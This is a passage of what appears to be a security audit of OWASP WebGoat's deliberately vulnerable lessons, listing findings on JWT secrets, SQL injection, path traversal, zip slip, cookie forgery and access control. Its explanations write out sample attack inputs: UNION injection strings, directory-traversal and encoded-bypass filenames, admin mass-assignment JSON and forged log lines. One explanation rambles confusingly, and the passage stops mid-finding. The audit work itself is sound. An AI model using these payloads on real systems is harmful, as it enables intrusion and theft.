        .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: No `setExpiration` is ever called, so issued access tokens are valid forever — a stolen token cannot be aged out. Additionally, `setIssuedAt` is set 10 days in the future, which corrupts any server-side or client-side logic relying on `iat` (e.g., token freshness checks, audit, revocation windows). A leaked token therefore remains a permanently usable credential.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] JWT signed with low-entropy secret chosen from a hardcoded dictionary wordlist
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key used for all issued tokens (`getSecretToken`, line 55) and for signature verification during login (line 63) is derived from one of only five hardcoded dictionary words, base64-encoded. Since the secret space contains just 5 candidates, an attacker can trivially brute-force it offline: obtain one token from `/JWT/secret/gettoken`, test each candidate word (base64-encoded) as the HS256 key, and recover the secret. Once known, the attacker can forge arbitrary JWTs — e.g., a token with `username: WebGoat` that passes the check at line 70 — fully bypassing the token-based authentication this endpoint enforces. A cryptographically random, sufficiently long secret should be used instead and stored outside the source code.

### [LOW] Exception message reflected back to the client in failed login response
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76-78`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the JWT parser is included in the response body for any submitted token. Parser error messages from jjwt can reveal internal details about why parsing/signature verification failed (e.g., distinguishing a malformed token from a bad signature, or leaking portions of the processed input), giving an attacker an oracle that assists in probing the token validation logic and crafting forged tokens. A generic error message should be returned instead of `e.getMessage()`.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
...
Jwts.builder()
    .setClaims(claims)
    .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
    .compact();
```
- **Explanation**: The HS512 signing key is a hardcoded, publicly visible constant (Base64 of `"victory"`). Anyone with access to the source (or who cracks the weak secret offline from a stolen token) can forge arbitrary tokens. By minting a token with `{"admin":"true","user":"Tom"}` and submitting it as the `access_token` cookie, an attacker passes the `isAdmin` check in `resetVotes` (line 202) and can reset all votes — full authorization bypass for any admin-gated functionality.

### [MEDIUM] Authentication bypass via substring match on username
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
- **Explanation**: The login endpoint performs no password verification at all and validates the username with `String.contains` against the concatenated string `"TomJerrySylvester"`. Any unauthenticated attacker can log in as a "valid" user by supplying any substring of that string (e.g. `user=om`, `user=erry`, `user=Sylvester`), receiving a signed `access_token` cookie. With that token, `getVotes` (line 144) grants the privileged `UserView` and `vote` (line 180) allows casting votes — authentication is effectively absent.

### [LOW] Session cookie set without HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie, which grants authenticated access to the voting API, is set without `HttpOnly` or `Secure` attributes. A successful XSS in the application could read the bearer token via `document.cookie`, and the cookie may be transmitted over plaintext HTTP, enabling token theft and session hijacking.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header used for key lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` header value is attacker-controlled (it comes from the JWT token submitted in the `token` request parameter) and is concatenated directly into a SQL query without any parameterization. An attacker crafts a JWT whose header contains e.g. `"kid": "x' UNION SELECT 'base64-encoded-secret' -- "` (or a `kid` that makes the query return an attacker-chosen key), causing the parser to verify the token's signature with a key the attacker knows. This lets the attacker forge an arbitrary signed JWT — for example one with `"username": "Tom"` — which is then accepted by the signature check, allowing unauthorized actions (here, resetting votes as another user). Depending on the underlying database (HSQLDB/other), the injection could also be escalated to stacked queries for data exfiltration or modification. Additionally, SQL error messages are returned to the user via `errorMessage[0]` (line 88), facilitating exploitation. The fix is to use a `PreparedStatement` with a bound parameter for `kid`, and ideally validate the `kid` against an allowlist format.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Password written to application logs (sensitive data exposure)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
this.password = UUID.randomUUID().toString();
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The generated admin password is written to the application log at `INFO` level. Base64 is a reversible encoding, not encryption, so any user or process with access to the application logs (log aggregation systems, shared log files, CI/CD log output, monitoring dashboards) can trivially decode it and recover the plaintext password. The attacker then submits it to `/LogSpoofing/log-bleeding` with `username=Admin` to pass the check, gaining unauthorized access to the admin identity in this flow. Credentials should never be logged, even encoded; the log statement should be removed or the value redacted.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Log injection / log spoofing via unsanitized user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-117 (Improper Output Neutralization for Logs) / CWE-150 (Improper Neutralization of Escape, Meta, or Control Sequences)
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
- **Explanation**: User-controlled input is embedded into a log stream (this endpoint simulates writing the username to a log view) without neutralizing line-breaking sequences. Only `\n` is rewritten to `<br/>` — which is exactly what enables the attack here — and carriage returns (`\r`), other control characters, and HTML line-break variants are not filtered. An attacker can submit a username such as `admin<br/>2024-01-01 INFO User admin logged in successfully`, causing a forged, attacker-crafted log entry to appear as a legitimate entry attributed to the `admin` user. This breaks the integrity of audit logs (CWE-117): an attacker can cover their tracks, frame another user, or inject misleading entries that mislead log analysis, SIEM correlation, and incident response. The weak blacklist (`<p>`/`<div>` only) is trivially bypassed, confirming the log content is fully attacker-controlled.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Insecure password hashing with static, predictable salt and exposure of password-derived hash
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916
- **Evidence**:
```java
protected String genUserHash(String username, String password, String passwordSalt)
    throws Exception {
  MessageDigest md = MessageDigest.getInstance("SHA-256");
  // salting is good, but static & too predictable ... short too for a salt
  String salted = password + passwordSalt + username;
  // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
  byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
  return Base64.getEncoder().encodeToString(hash);
}
```
- **Explanation**: The code derives a "user hash" by hashing the plaintext password with a single static, predictable, short salt (shared across all users) using a fast, unsalted-per-user digest (SHA-256) instead of a proper password hashing scheme (bcrypt, scrypt, Argon2, PBKDF2). Since the salt is static and the construction is deterministic (`SHA-256(password + salt + username)`), an attacker who obtains any exposed hash (this object is explicitly meant to be displayed to admins, and the hash is stored on a display DTO via the public getter generated at line 12–13) can mount efficient offline dictionary/brute-force attacks: precomputed rainbow tables per username can be built, and all users share the same salt, so one cracking effort applies to every account. Recovery of the plaintext password impacts not only WebGoat but any other service where the user reuses that password. Additionally, `DisplayUser` carries the password-derived hash on a class intended only for displaying user attributes, needlessly exposing credential-equivalent data to whoever can read these objects (e.g., in admin user-listing endpoints, logs, or serialized responses).

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user creation endpoint (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The `addUser` endpoint performs no authorization check whatsoever — unlike `usersFixed`, which at least verifies `currentUser.isAdmin()`. Any authenticated (or, depending on the surrounding Spring Security config, even unauthenticated) user can `POST` to `/access-control/users` and create arbitrary user accounts. Since the request body is bound directly to the `User` entity, the attacker fully controls every field, including the admin flag (see mass assignment below). This is a classic hidden-endpoint/missing-function-level-access-control flaw: the privileged operation is simply not linked in the UI, but the server-side handler is open to anyone. Impact: complete takeover of the user-management function, leading to privilege escalation.

### [HIGH] Mass assignment allows setting privileged fields on the User entity
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81-83`
- **CWE**: CWE-915
- **Evidence**:
```java
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The request body is deserialized directly into the `User` domain entity and persisted without any field filtering or DTO mapping. An attacker can supply `{"username":"hacker","password":"...","admin":true}` (matching the entity's property names) to self-assign administrative privileges in a single request. Combined with the missing authorization check above, this yields a trivial privilege escalation to admin.

### [MEDIUM] Sensitive information disclosure: user list exposes password hashes with a static, known salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
- **CWE**: CWE-200
- **Evidence**:
```java
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
    displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
...
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
```
- **Explanation**: Both `GET /access-control/users` handlers return `DisplayUser` objects built from all users in the repository, salted with the hardcoded constant `PASSWORD_SALT_SIMPLE` (imported from `MissingFunctionAC`). There is no authorization check limiting who may enumerate users or view their credential material, and the salt is a compile-time constant shared by all accounts. Any user who can reach the endpoint obtains the full user list including password hash material (the JSON variant at line 50-59 returns it directly as `@ResponseBody`), enabling offline cracking of all accounts. The salted hash should never leave the server, and user enumeration should be restricted/authorized.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The endpoint takes an attacker-controlled `url` request parameter and passes it directly into the Spring `redirect:` view prefix, causing the server to issue an HTTP 302 to any destination without any validation. The endpoint is reachable unauthenticated (no authorization is enforced on the mapping). An attacker can craft a link such as `https://<webgoat-host>/OpenRedirect/realRedirect?url=https://evil.example.com/phish` and distribute it to victims; because the redirect originates from the trusted application's domain, it can be abused for phishing, malware distribution, and to lend credibility to malicious links (e.g., in OAuth/token-carrying flows where the redirect target can leak credentials in the URL). Impact includes phishing and potential credential/session leakage via the `Referer` header or URL parameters carried through the redirect.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal in File Upload via User-Controlled `fullName` Parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:41`
- **CWE**: CWE-22
- **Evidence**:
```java
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The `fullName` request parameter is fully attacker-controlled and is passed unvalidated into `execute()` (defined in `ProfileUploadBase`), where it is used to construct the destination path for the uploaded file under the WebGoat home directory. Because no sanitization or canonicalization check is applied before the file is written, an attacker can supply traversal sequences in `fullName` (e.g. `fullName=../../../../../etc/passwd` or on Windows `..\..\..\secret.jsp`) to write the uploaded file to arbitrary locations on the server's filesystem, outside the intended profile directory. Depending on the deployment environment this enables overwriting configuration files, dropping web shell content into servable paths, or corrupting system files — resulting in remote code execution or full system compromise. The class is explicitly a path-traversal lesson endpoint, and the vulnerability is reachable via an unauthenticated-to-any-logged-in-user `POST /PathTraversal/profile-upload` request with a crafted multipart body.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in file upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is used unvalidated as the target file name. An attacker can submit a name containing traversal sequences such as `../../../etc/profile` or `..\\..\\webapps\\app\\shell.jsp` to create/overwrite files anywhere the application process has write permissions. The write happens *before* the `attemptWasMade(...)` canonical-path check, which only influences the response (success/failure feedback) — it does not prevent the write. Impact: arbitrary file creation/overwrite on the server, potentially leading to remote code execution (e.g., overwriting config files, cron entries, or webapp scripts).

### [MEDIUM] Path traversal in user directory creation allows arbitrary directory deletion
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70-74`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: The `username` value is concatenated into the base path without sanitization. If `username` is attacker-controlled (it is passed into `execute`/`cleanupAndCreateDirectoryForUser` as a parameter rather than derived solely from the session), a value like `../../<target>` resolves outside the WebGoat home directory. Since any pre-existing directory at that location is deleted recursively before being recreated, an attacker can delete arbitrary directories on the server (denial of service, destruction of application data). The same unsanitized concatenation occurs in `getProfilePictureAsBase64` (line 103).

### [LOW] Internal exception message disclosed in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:63-64`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (IOException e) {
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw `IOException` message is returned to the client. Filesystem exception messages typically contain absolute server paths and OS-specific details, giving an attacker useful reconnaissance information (e.g., confirming the installation directory when probing traversal payloads).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [MEDIUM] Path traversal filter bypass via naive "../" removal
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory) / CWE-23
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a single, non-repeating `String.replace("../", "")` on the user-controlled `fullName` parameter, which is then passed to the upload logic (which resolves it against the WebGoat home directory). This sanitization is trivially bypassable:
  - `....//` → after the single replacement pass removes the embedded `../`, the remaining string is `../`, restoring the traversal sequence (classic non-recursive filter bypass).
  - `..%2f` or `..%5c` if the filename is URL-decoded downstream, and `..\` on Windows-based deployments where the backslash is a path separator.
  
  An attacker can therefore upload a file to arbitrary locations on the server filesystem (e.g., `fullNameFix=....//....//tmp/evil.jsp`), overwriting files or planting executable content. The impact is arbitrary file write relative to the application's working directory, potentially leading to remote code execution depending on where files are written. A robust fix requires canonicalizing the path first and rejecting (not rewriting) any resolved path that escapes the intended upload directory, e.g., `Path.normalize()` + `startsWith(baseDir)` validation.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal in profile picture retrieval via URL-encoded input
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:99-101`
- **CWE**: CWE-23 (Relative Path Traversal) / CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");

  if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
    return ResponseEntity.ok()
        .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
        .body(FileCopyUtils.copyToByteArray(catPicture));
  }
```
- **Explanation**: The blacklist check operates on the **raw** query string (`request.getQueryString()`), but `request.getParameter("id")` returns the **URL-decoded** value. An attacker bypasses the filter by URL-encoding the traversal sequence, e.g. `GET /PathTraversal/random-picture?id=%2e%2e%2fpath-traversal-secret.jpg`, which passes the `..`/`/` check (the raw string contains only `%2e%2e%2f`) yet decodes to `../path-traversal-secret.jpg`. The resulting `File` resolves outside `catPicturesDirectory` (the secret file is written two directories up in `initAssignment()`), and the file contents are returned in the HTTP response body. The same technique allows reading any `.jpg`-suffixed file (and on Windows, any file via `\` or by appending junk after a `..%5c` traversal since only the name check is suffix-based — actually the `.jpg` is appended, but `id=../../etc/passwd%00` style tricks aside, arbitrary traversal to any directory is possible). Impact: arbitrary file read outside the intended directory, leaking sensitive server files.

### [MEDIUM] Arbitrary directory listing via traversal in error path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-548 (Exposure of Information Through Directory Listing)
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the constructed file does not exist, the endpoint returns a listing of all files in the resolved file's parent directory. Combined with the same URL-encoding bypass (`id=%2e%2e%2f%2e%2e%2fnonexistent`), an attacker can enumerate the contents of arbitrary directories on the server (e.g. the user home, configuration directories), disclosing file and directory names that aid further attacks. The resolved path is also reflected unencoded into the `Location` response header, enabling header-based leakage of the traversed path.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — arbitrary file write via malicious zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name (`e.getName()`) is used directly to construct the extraction path without any validation or canonicalization check. An attacker crafts a zip archive containing an entry named e.g. `../../../../../../../etc/passwd` (or `..\\..\\webapps\\app\\shell.jsp` on Windows). `new File(tmpZipDirectory, e.getName())` resolves the `..` segments outside the temporary extraction directory, and `Files.copy(..., REPLACE_EXISTING)` then writes attacker-controlled content to an arbitrary filesystem location writable by the application user. Combined with `REPLACE_EXISTING`, this allows overwriting existing files (e.g., configuration files, cron scripts, JSP pages), leading to remote code execution or full server compromise depending on deployment. The fix is to verify that the canonical path of the target file starts with the canonical path of the extraction directory before copying.

### [MEDIUM] Path traversal via user-controlled filename when saving uploaded archive
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is attacker-controlled (it comes from the multipart request headers) and is never sanitized. A filename such as `../../../../tmp/evil.zip` causes `Path.resolve()` to produce a path outside the temporary directory, letting the attacker write the uploaded file's bytes to an arbitrary location on the server (e.g., overwriting a startup script or dropping a file into a web-served directory). The filename should be stripped to its basename (or replaced with a server-generated random name) before use.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Forged session cookie due to missing integrity protection (cookie spoofing)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-97`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-565 (Reliance on Cookies without Validation and Integrity Checking)
- **Evidence**:
```
String newCookieValue = EncDec.encode(lowerCasedUsername);
...
private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      ...
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
```
- **Explanation**: The authentication cookie `spoof_auth` is only *encoded* (via `EncDec.encode`), not cryptographically signed or authenticated (no HMAC, no server-side session token). Anyone who obtains or guesses the encoding (e.g., logs in as `webgoat` and observes the cookie value at line 80, or reverses the reversible encoding) can re-encode the value `tom` and set the `spoof_auth` cookie themselves. `cookieLoginFlow` then trusts the decoded username and grants success (i.e., authenticates as user `tom`) without any password check or MAC verification. Impact: complete authentication bypass / user impersonation by cookie forging. The cookie should be a signed, keyed token (HMAC with a server secret) or an opaque server-side session identifier.

### [LOW] Reflected exception message to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
```
- **Explanation**: The raw exception message from decoding an attacker-controlled cookie value is reflected back in the HTTP response. Depending on the exception type, this can leak internal implementation details (class names, stack-derived messages, encoding internals) that aid an attacker in crafting a valid forged cookie. Error details should be logged server-side and a generic message returned to the client.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Authentication cookie protected only by reversible obfuscation with recoverable "salt" (cookie forgery / authentication bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327
- **Evidence**:
```java
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
...
String decoded = base64Decode(encodedValue);
decoded = hexDecode(decoded);
decoded = revert(decoded);
return decoded.substring(0, decoded.length() - SALT.length());
```
- **Explanation**: The cookie value is "protected" only by a chain of fully reversible transformations (append salt → reverse → hex → Base64). No keyed cryptographic primitive (HMAC, encryption, signature) is used, so anyone who can run the same transformations can forge a cookie. Moreover, the static `SALT` is trivially recoverable from a single legitimate cookie: decoding it yields the plaintext value, and the remaining suffix of the reversed string (before `substring` strips it) is exactly the salt. An attacker who captures or is issued one valid cookie can extract the salt, then compute `base64(hex(reverse(chosenValue + salt)))` to forge a cookie for any identity (e.g., an admin), resulting in complete authentication bypass. The use of `RandomStringUtils.randomAlphabetic(10)` for the salt does not mitigate this, since the algorithm's security must not depend on salt secrecy that is leaked by any token.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
return executeSqlInjection(connection, query, usedUnion);
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The HTTP request parameter `userid_6a` (bound at line 44 to `POST /SqlInjectionAdvanced/attack6a`) is concatenated directly into the SQL statement at line 54 and executed via `Statement.executeQuery()` at line 72, with no parameterization or sanitization. An attacker can inject arbitrary SQL — e.g. `Smith' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --` (the payload hinted at in the comment on lines 46–47) — to read data from other tables in the database (including the `user_system_data` table with passwords/cookies). Depending on the underlying H2/DB configuration, stacked or error-based techniques could also be used to enumerate or modify data. The `unionQueryChecker` (line 64–66) only detects whether a UNION was used for lesson-scoring purposes; it does not block anything. The correct fix is to use a `PreparedStatement` with a bound parameter for `last_name`.

Note: this is an intentionally vulnerable lesson in OWASP WebGoat, but as written the endpoint is a genuine, remotely exploitable SQL injection in the deployed application (protected only by WebGoat's session authentication).

### [LOW] Verbatim SQL query and database error messages reflected in responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:58-59`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
    .build();
```
- **Explanation**: Exception messages (lines 58–59 and 89–90) and the fully constructed SQL query are returned verbatim in HTTP responses. This gives attackers direct feedback on database internals (table/column names, DB engine via error text), facilitating error-based SQL injection and reconnaissance. Errors should be logged server-side and generic messages returned to the client.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-controlled request parameter `action_string` is concatenated directly into the SQL statement and executed via `Statement.executeQuery()`. An attacker can supply arbitrary SQL, e.g. `%' UNION SELECT ... --` to read arbitrary tables in the database, or use stacked/error-based techniques depending on the backend (HSQLDB). Since the result set is rendered back to the user via `SqlInjectionLesson8.generateTable(results)`, this is a fully exploitable, attacker-controlled data read. The statement should be a `PreparedStatement` with a bound parameter (including the `%` wildcards passed as part of the parameter).

### [LOW] Reflected XSS via unencoded exception message in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79-82`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
.build();
```
- **Explanation**: The raw `SQLException` message is concatenated into the HTML response without output encoding. Database error messages for HSQLDB typically embed the offending SQL text, which contains the attacker-supplied `action_string` (e.g., `<script>alert(1)</script>` injected into the parameter causes the malformed query's error message to reflect the payload). The same pattern exists at line 91 with the outer exception handler. Since the payload is reflected back in the victim's own request (self-XSS unless the endpoint is reachable via attacker-crafted POST), this is rated LOW, but it is still a concrete injection sink that should be HTML-encoded before inclusion in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation into PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although `PreparedStatement` is used, only `login_count` is bound as a parameter. The `userid` request parameter (`accountName`) is concatenated directly into the SQL string before the statement is prepared, so any attacker-supplied SQL in the `userid` parameter is executed. For example, sending `userid=1 or 1=1` (or a `UNION SELECT` payload) alters the query logic, allowing an attacker to extract arbitrary rows from `user_data` — as demonstrated by the fact that the lesson's own success condition (`results.getRow() >= 6`) is reachable purely through injection. Depending on the underlying database (HSQLDB/MySQL in WebGoat), stacked queries or UNION-based extraction can disclose the full contents of the database. The `PreparedStatement` here provides no protection because the injection happens before parameterization.

### [MEDIUM] Reflected XSS through query output echoed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
